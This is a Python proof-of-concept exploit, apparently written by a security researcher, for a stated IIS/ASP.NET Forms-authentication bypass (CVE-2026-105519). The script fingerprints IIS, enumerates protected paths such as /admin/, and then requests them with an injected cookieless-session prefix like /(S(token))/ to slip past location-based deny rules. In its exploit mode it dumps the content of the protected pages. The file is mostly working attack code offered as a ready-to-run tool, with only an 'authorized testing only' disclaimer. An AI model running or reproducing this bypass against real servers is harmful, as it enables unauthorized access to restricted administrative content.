# -*- coding: utf-8 -*-
#!/usr/bin/env python
"""
  ___  _   _ ___      ___  ___  ___  ___      _  ___  ___ ___ _  ___
 / __|| | | | __|    |_  )/ _ \|_  )/ __|    / |/ _ \| __|| __|| |/ _ \
| (__ | |_| | |_      / /| (_) / /| (_ |    | || (_) |__ \|__ \| |\_, /
 \___|  \__/|___|    /___|\___/___| \___|    |_|\___/|___/|___/|_| /_/

CVE-2026-105519  |  IIS Path Equivalence Auth Bypass  |  By August Vansickle

aspnet_filter.dll (the ASP.NET 4 ISAPI filter) strips the cookieless session
token from the request path before the managed pipeline starts. On unpatched
iisutil.dll / iisRtl.dll builds, the query-string start pointer is stale after
the strip, so UrlAuthorizationModule evaluates the original path -- with the
/(S(token))/ prefix still in place. That path does not match any
<location path="admin"> rule, the deny never fires, and the resource is served
unauthenticated.

Affected: IIS + ASP.NET 4 with <location>-based Forms auth deny rules,
          iisutil.dll / iisRtl.dll <= 10.0.19041.1826
Fixed:    KB5143583 (iisutil.dll + iisRtl.dll, Dec 2026 out-of-band update)

For authorized security testing only.
"""
from __future__ import print_function
import argparse
import random
import re
import string
import sys
import time
import requests
import urllib3
urllib3.disable_warnings()

TIMEOUT    = 10
USER_AGENT = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

# ---------------------------------------------------------------------------
# Colour / output helpers (Python 2/3 safe, degrades gracefully off-tty)
# ---------------------------------------------------------------------------

def _c(*codes):
    if sys.stdout.isatty():
        return "\033[" + ";".join(str(x) for x in codes) + "m"
    return ""

def _red(s):    return _c(31)  + s + _c(0)
def _green(s):  return _c(32)  + s + _c(0)
def _yellow(s): return _c(33)  + s + _c(0)
def _cyan(s):   return _c(36)  + s + _c(0)
def _bold(s):   return _c(1)   + s + _c(0)
def _dim(s):    return _c(2)   + s + _c(0)

_SEP_THIN  = "  " + "-" * 56
_SEP_THICK = "  " + "=" * 56

BANNER = r"""
  ___  _   _ ___      ___  ___  ___  ___      _  ___  ___ ___ _  ___
 / __|| | | | __|    |_  )/ _ \|_  )/ __|    / |/ _ \| __|| __|| |/ _ \
| (__ | |_| | |_      / /| (_) / /| (_ |    | || (_) |__ \|__ \| |\_, /
 \___|  \__/|___|    /___|\___/___| \___|    |_|\___/|___/|___/|_| /_/
"""

def _print_banner():
    print(_cyan(BANNER))
    print("  " + _bold("IIS Path Equivalence Auth Bypass") + "  |  " + _bold("By August Vansickle"))
    print(_dim("  aspnet_filter.dll stale pointer  |  <location>-based Forms auth bypass"))
    print(_dim("  Authorized testing only"))
    print(_dim(_SEP_THIN))
    print()

def _info(label, value):
    print(_dim("  >>  ") + _dim(label.ljust(14)) + _bold(value))

def _probe(msg):
    print(_dim("  [~]  " + msg))

def _ok(msg):
    print(_green("  [+]  ") + msg)

def _warn(msg):
    print(_yellow("  [!]  ") + msg)

def _err(msg):
    print(_red("  [x]  ") + msg)

def _try(label, canon_code, bypass_code):
    hit = bypass_code == 200 and canon_code in (301, 302, 401, 403)
    marker = _green("[HIT]") if hit else _dim("     ")
    print(_dim("  [~]  ") + marker + "  " +
          _dim(label.ljust(50)) +
          "  canon=" + str(canon_code) +
          "  bypass=" + (_bold(_green(str(bypass_code))) if hit else str(bypass_code)))

def _print_vulnerable(result):
    p      = result["protected_dir"]
    f      = result["file"]
    burl   = result.get("bypass_url_display", result["bypass_url"])
    bwire  = result["bypass_url"]
    cc     = result["canonical_code"]
    bc     = result["bypass_code"]
    bl     = result["body_len"]
    tok    = result.get("token", "?")
    prefix = result.get("prefix", "S")

    print()
    print(_red(_SEP_THICK))
    print(_red("  >>  ") + _bold("CONFIRMED VULNERABLE") + _dim("  --  CVE-2026-105519"))
    print(_red(_SEP_THICK))
    print(_red("  >>  ") + "  Bypass URL   : " + _bold(burl))
    print(_red("  >>  ") + "  Confidence   : " + _bold("HIGH"))
    print(_red("  >>  ") + "  Response     : " + _bold(str(bl) + " bytes"))
    print(_red(_SEP_THICK))
    print()
    print(_dim("  Proof (status code differential):"))
    print(_dim("    GET /{0}/{1:<36} -> HTTP {2}  (UrlAuth fires, blocks anonymous)".format(p, f, cc)))
    print(_green("    GET /({0}(token))/{1}/{2:<20} -> HTTP {3}  (UrlAuth skipped, served unauthenticated)".format(prefix, p, f, bc)))
    print()
    print(_dim("  Mechanism:"))
    print(_dim("    aspnet_filter.dll strips /({0}(token))/ before managed pipeline".format(prefix)))
    print(_dim("    Unpatched IIS: UrlAuth still evaluates the original path:"))
    print(_dim("      /({0}({1}))/{2}/{3}".format(prefix, tok, p, f)))
    print(_dim('    -> does NOT match <location path="{0}"> -> deny skipped -> HTTP 200'.format(p)))
    print(_dim("    Patched (KB5143583): UrlAuth sees /{0}/{1} -> deny fires -> HTTP 302".format(p, f)))
    print()

def _print_not_vulnerable(reason):
    print()
    print(_yellow(_SEP_THIN))
    print(_yellow("  --  ") + _bold("NOT VULNERABLE"))
    print(_yellow(_SEP_THIN))
    print(_yellow("  --  ") + reason)
    print(_yellow(_SEP_THIN))
    print()


# ---------------------------------------------------------------------------
# Cookieless token helpers
# ---------------------------------------------------------------------------

_SESSION_CHARS = string.ascii_lowercase + "012345"
_TOKEN_PREFIXES = ["S", "F", "A", "X"]

def make_token(length=24):
    return "".join(random.choice(_SESSION_CHARS) for _ in range(length))

def bypass_url(target, protected_dir, file_path, token=None, prefix="S"):
    if token is None:
        token = make_token()
    target        = target.rstrip("/")
    protected_dir = protected_dir.strip("/").split("/")[0]
    file_path     = file_path.lstrip("/")
    return "{0}/({1}({2}))/{3}/{4}".format(target, prefix, token, protected_dir, file_path)

def bypass_url_display(target, protected_dir, file_path, token="<token>", prefix="S"):
    target        = target.rstrip("/")
    protected_dir = protected_dir.strip("/").split("/")[0]
    file_path     = file_path.lstrip("/")
    return "{0}/(S({1}))/{2}/{3}".format(target, token, protected_dir, file_path)


# ---------------------------------------------------------------------------
# Candidate paths and filenames
# ---------------------------------------------------------------------------

PROTECTED_CANDIDATES = [
    "/admin/",
    "/admin/Default.aspx",
    "/admin/index.aspx",
    "/manage/",
    "/management/",
    "/dashboard/",
    "/secure/",
    "/restricted/",
    "/portal/",
    "/api/",
    "/internal/",
    "/staff/",
    "/backend/",
    "/cms/",
    "/config/",
    "/system/",
]

FILE_CANDIDATES = [
    "Default.aspx",
    "index.aspx",
    "Secret.aspx",
    "data.aspx",
    "admin.aspx",
    "dashboard.aspx",
    "users.aspx",
    "config.aspx",
    "home.aspx",
    "main.aspx",
]


# ---------------------------------------------------------------------------
# HTTP helpers
# ---------------------------------------------------------------------------

def _get(url, allow_redirects=False):
    try:
        return requests.get(
            url,
            headers={"User-Agent": USER_AGENT},
            timeout=TIMEOUT,
            verify=False,
            allow_redirects=allow_redirects,
        )
    except Exception:
        return None

def _code(r):
    return r.status_code if r else 0


# ---------------------------------------------------------------------------
# Stage 1 -- fingerprint IIS + Forms authentication
# ---------------------------------------------------------------------------

def detect_forms_auth(target, verbose):
    result = {"iis": False, "version": None, "forms_auth": False}
    probe_paths = ["/", "/index.aspx", "/default.aspx"] + PROTECTED_CANDIDATES[:8]

    for path in probe_paths:
        r = _get("{0}{1}".format(target, path))
        if r is None:
            continue

        server = r.headers.get("Server", "")
        if re.search(r"Microsoft-IIS", server, re.I):
            result["iis"] = True
            m = re.search(r"Microsoft-IIS/([\d.]+)", server, re.I)
            if m and not result["version"]:
                result["version"] = m.group(1)

        if r.status_code in (301, 302):
            location = r.headers.get("Location", "")
            if re.search(r"login|logon|signin|auth", location, re.I):
                result["forms_auth"] = True

        if verbose:
            _probe("{0:<30} -> HTTP {1}  Server: {2}  Location: {3}".format(
                path, r.status_code, server, r.headers.get("Location", "")))

        if result["iis"] and result["forms_auth"]:
            break

    return result


# ---------------------------------------------------------------------------
# Stage 2 -- find protected paths
# ---------------------------------------------------------------------------

def find_protected_paths(target, verbose):
    protected = []
    seen = set()
    for path in PROTECTED_CANDIDATES:
        r = _get("{0}{1}".format(target, path))
        if r and r.status_code in (301, 302):
            location = r.headers.get("Location", "")
            if re.search(r"login|logon|signin|auth", location, re.I):
                dirname = path.strip("/").split("/")[0]
                if dirname not in seen:
                    seen.add(dirname)
                    protected.append(path)
                    if verbose:
                        _ok("Protected: {0} -> {1} -> {2}".format(path, r.status_code, location))
    return protected


# ---------------------------------------------------------------------------
# Stage 3 -- attempt the bypass
# ---------------------------------------------------------------------------

def _try_bypass(target, p, fname, token, prefix, verbose):
    canonical  = "{0}/{1}/{2}".format(target, p, fname)
    r_canon    = _get(canonical)
    canon_code = _code(r_canon)

    if canon_code not in (301, 302, 401, 403):
        return None

    burl     = bypass_url(target, p, fname, token, prefix)
    r_bypass = _get(burl)
    byp_code = _code(r_bypass)

    if verbose:
        _try("({0}({1}...)) {2}/{3}".format(prefix, token[:6], p, fname), canon_code, byp_code)

    return {
        "success":            byp_code == 200,
        "bypass_url":         burl,
        "bypass_url_display": bypass_url_display(target, p, fname, token, prefix),
        "canonical_url":      canonical,
        "bypass_code":        byp_code,
        "canonical_code":     canon_code,
        "protected_dir":      p,
        "file":               fname,
        "token":              token,
        "prefix":             prefix,
        "body":               r_bypass.text if r_bypass else "",
        "body_len":           len(r_bypass.content) if r_bypass else 0,
    }


def attempt_bypass(target, protected_path, token, file_hint, verbose):
    p = protected_path.strip("/").split("/")[0]
    files = [file_hint] if file_hint else FILE_CANDIDATES
    result = {"success": False, "protected_dir": p}

    for fname in files:
        for prefix in _TOKEN_PREFIXES:
            r = _try_bypass(target, p, fname, token, prefix, verbose)
            if r is None:
                break
            result = r
            if result["success"]:
                return result

    return result


# ---------------------------------------------------------------------------
# Check mode
# ---------------------------------------------------------------------------

def check(target, token, file_hint, verbose):
    _print_banner()
    _info("Target",  target)
    _info("Token",   token[:8] + "..." + token[-4:])
    _info("Mode",    "scan")
    print(_dim(_SEP_THIN))
    print()

    t0 = time.time()

    print(_dim("  Stage 1  --  fingerprinting IIS + Forms authentication"))
    info = detect_forms_auth(target, verbose)

    if not info["iis"]:
        _err("Microsoft-IIS not detected on target")
        _print_not_vulnerable("Microsoft-IIS not detected on target")
        return 0

    ver = "IIS/{0}".format(info["version"]) if info["version"] else "IIS"
    _ok("{0} detected".format(ver))

    if not info["forms_auth"]:
        _err("No Forms authentication redirect found")
        _print_not_vulnerable(
            "{0} detected but no ASP.NET Forms auth redirect observed.\n"
            "  CVE-2026-105519 requires Forms auth + <location> access restrictions.".format(ver)
        )
        return 0

    _ok("Forms authentication confirmed")
    print()

    print(_dim("  Stage 2  --  locating protected paths"))
    protected = find_protected_paths(target, verbose)

    if not protected:
        _warn("No protected paths found in candidate list")
        _print_not_vulnerable(
            "Forms auth detected but no <location>-protected paths found.\n"
            "  Try --exploit --protected-path /CUSTOM_PATH/"
        )
        return 0

    _ok("Protected paths: {0}".format([p.strip("/").split("/")[0] for p in protected]))
    print()

    print(_dim("  Stage 3  --  attempting bypass"))
    for ppath in protected:
        result = attempt_bypass(target, ppath, token, file_hint, verbose)
        if result.get("success"):
            elapsed = time.time() - t0
            _info("Elapsed", "{0:.1f}s".format(elapsed))
            _print_vulnerable(result)
            return 1

    elapsed = time.time() - t0
    _info("Elapsed", "{0:.1f}s".format(elapsed))
    _print_not_vulnerable(
        "IIS + Forms auth + protected paths confirmed, but bypass returned {0}.\n"
        "  Target may be patched (KB5143583). Try -v or --exploit with --protected-path and --file.".format(
            result.get("bypass_code", "N/A") if result else "N/A"
        )
    )
    return 0


# ---------------------------------------------------------------------------
# Exploit mode
# ---------------------------------------------------------------------------

def exploit(target, protected_path, token, file_hint, verbose):
    _print_banner()
    _info("Target",    target)
    _info("Path",      protected_path)
    _info("Token",     token[:8] + "..." + token[-4:])
    _info("Mode",      "exploit")
    print(_dim(_SEP_THIN))
    print()

    t0 = time.time()

    result = attempt_bypass(target, protected_path, token, file_hint, verbose)

    elapsed = time.time() - t0
    _info("Elapsed", "{0:.1f}s".format(elapsed))

    if result.get("success"):
        _print_vulnerable(result)
        print(_dim("  " + _SEP_THIN[2:]))
        print(_dim("  Response body:"))
        print(_dim("  " + _SEP_THIN[2:]))
        print(result["body"])
    else:
        byp_code = result.get("bypass_code", "N/A")
        can_code = result.get("canonical_code", "N/A")
        burl     = result.get("bypass_url_display", result.get("bypass_url", "N/A"))
        _err("Bypass did not succeed.")
        print()
        print(_dim("  Bypass URL  : ") + burl)
        print(_dim("  Bypass code : ") + str(byp_code))
        print(_dim("  Canon code  : ") + str(can_code))
        print()
        _print_not_vulnerable(
            "Bypass returned HTTP {0} (expected 200).\n"
            "  Target may be patched (KB5143583), or filenames differ.\n"
            "  Try -v for probe details or --file to specify a known filename.".format(byp_code)
        )


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def main():
    parser = argparse.ArgumentParser(
        description="CVE-2026-105519 IIS Path Equivalence Auth Bypass PoC  |  By August Vansickle",
        epilog="For authorized security testing only.",
    )
    parser.add_argument("-t", "--target", required=True,
                        help="Target base URL, e.g. http://10.0.0.1")
    parser.add_argument("--exploit", action="store_true",
                        help="Exploit mode: attempt bypass and dump response body")
    parser.add_argument("--protected-path", default="/admin/",
                        help="Protected path to target in exploit mode (default: /admin/)")
    parser.add_argument("--file",
                        help="Specific filename to try (e.g. Secret.aspx)")
    parser.add_argument("--token",
                        help="Override the generated session token (default: random 24-char)")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="Verbose probe output")
    parser.add_argument("--timeout", type=int, default=10,
                        help="Request timeout in seconds (default: 10)")
    args = parser.parse_args()

    global TIMEOUT
    TIMEOUT = args.timeout

    target = args.target.strip().rstrip("/")
    target = re.sub(r"^https?://+(https?://)", r"\1", target)
    if not target.startswith(("http://", "https://")):
        target = "http://{0}".format(target)

    token = args.token if args.token else make_token()

    if args.exploit:
        exploit(target, args.protected_path, token, args.file, args.verbose)
    else:
        sys.exit(check(target, token, args.file, args.verbose))


if __name__ == "__main__":
    main()
